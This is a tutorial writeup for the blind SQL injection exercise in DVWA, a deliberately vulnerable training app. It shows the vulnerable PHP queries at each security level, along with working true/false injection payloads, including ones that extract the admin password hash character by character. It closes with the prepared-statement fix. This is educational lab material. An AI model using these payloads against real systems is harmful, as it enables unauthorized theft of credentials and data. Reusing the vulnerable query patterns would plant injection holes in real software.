# SQL Injection (Blind) (DVWA Writeup)

| | |
|---|---|
| **Vulnerability** | SQL Injection (Blind) |
| **OWASP** | A03:2021 – Injection |
| **Levels** | Low, Medium, High, and the Impossible fix |
| **Tools** | A web browser, `curl` |
| **You will learn** | How to read data when the page never shows it, one yes/no question at a time |

## The idea

This is the same bug as [SQL Injection](../sql-injection/README.md), but the page never shows you any data — it only tells you whether a row **exists**:

```
User ID exists in the database.
User ID is MISSING from the database.
```

That one bit of yes/no is enough. You ask the database true/false questions and read the answer off the page, one question at a time. This is **blind** SQL injection.

Log in as `admin` / `password`, set the level in **DVWA Security**, then use the User ID box.

## Low

The ID goes straight into a query inside quotes:

```php
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```

**Step 1 — confirm the injection** with a question you already know the answer to:

```
1' AND 1=1-- -   ->  User ID exists in the database.
1' AND 1=2-- -   ->  User ID is MISSING from the database.
```

Same ID, opposite answers — so our logic is running inside the query.

**Step 2 — ask about real data.** Is the database named `dvwa`?

```
1' AND database()='dvwa'-- -   ->  User ID exists in the database.
```

Yes.

**Step 3 — read the admin password hash, one character at a time.** Ask what the first character is:

```
1' AND substring((SELECT password FROM users WHERE user='admin'),1,1)='5'-- -   ->  exists
1' AND substring((SELECT password FROM users WHERE user='admin'),1,1)='a'-- -   ->  MISSING
```

The first character is `5`, not `a`. Move to position 2, then 3, and so on, and you spell out the whole hash. A tool like **sqlmap** does exactly this, thousands of questions a second.

## Medium

Medium is a POST with the quotes escaped — but the ID sits in the query with **no quotes**, so you don't need any:

```php
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```

```
1 AND 1=1   ->  User ID exists in the database.
1 AND 1=2   ->  User ID is MISSING from the database.
```

The same character-by-character extraction works, just without the `'`.

## High

High reads the ID from a **cookie**, keeps the quotes and `LIMIT 1`, and adds a random `sleep` on some misses to confuse timing tools:

```php
$id = $_COOKIE[ 'id' ];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
```

The yes/no text still leaks the answer, so set the `id` cookie to your payload:

```
id = 1' AND 1=1-- -   ->  User ID exists in the database.
id = 1' AND 1=2-- -   ->  User ID is MISSING from the database.
```

The random delay only adds noise; the true/false message is still a clean oracle.

## The fix — Impossible

```php
if( is_numeric( $id ) ) {
    $id = intval( $id );
    $data = $db->prepare( 'SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;' );
    $data->bindParam( ':id', $id, PDO::PARAM_INT );
}
```

The ID must be a number and goes in through a prepared statement, with a CSRF token on top. There is no quote to break out of and no logic to inject — the yes/no answer now only ever tells you about a real user ID.

## Common mistakes

- **Expecting data on the page.** There is none — you only get exists / missing. Build your questions around that.
- **Using quotes at Medium.** The context is numeric; send a plain number.
- **Giving up at High because of the delay.** The text answer still works; the sleep is only there to fool time-based tools.

## Practice

Find the **length** of the admin hash before you read it: ask `1' AND length((SELECT password FROM users WHERE user='admin'))=32-- -`. Does it exist? What does that tell you about the hash?

---

[← SQL Injection](../sql-injection/README.md) | [All DVWA writeups](../README.md) | [Weak Session IDs →](../weak-session-ids/README.md)
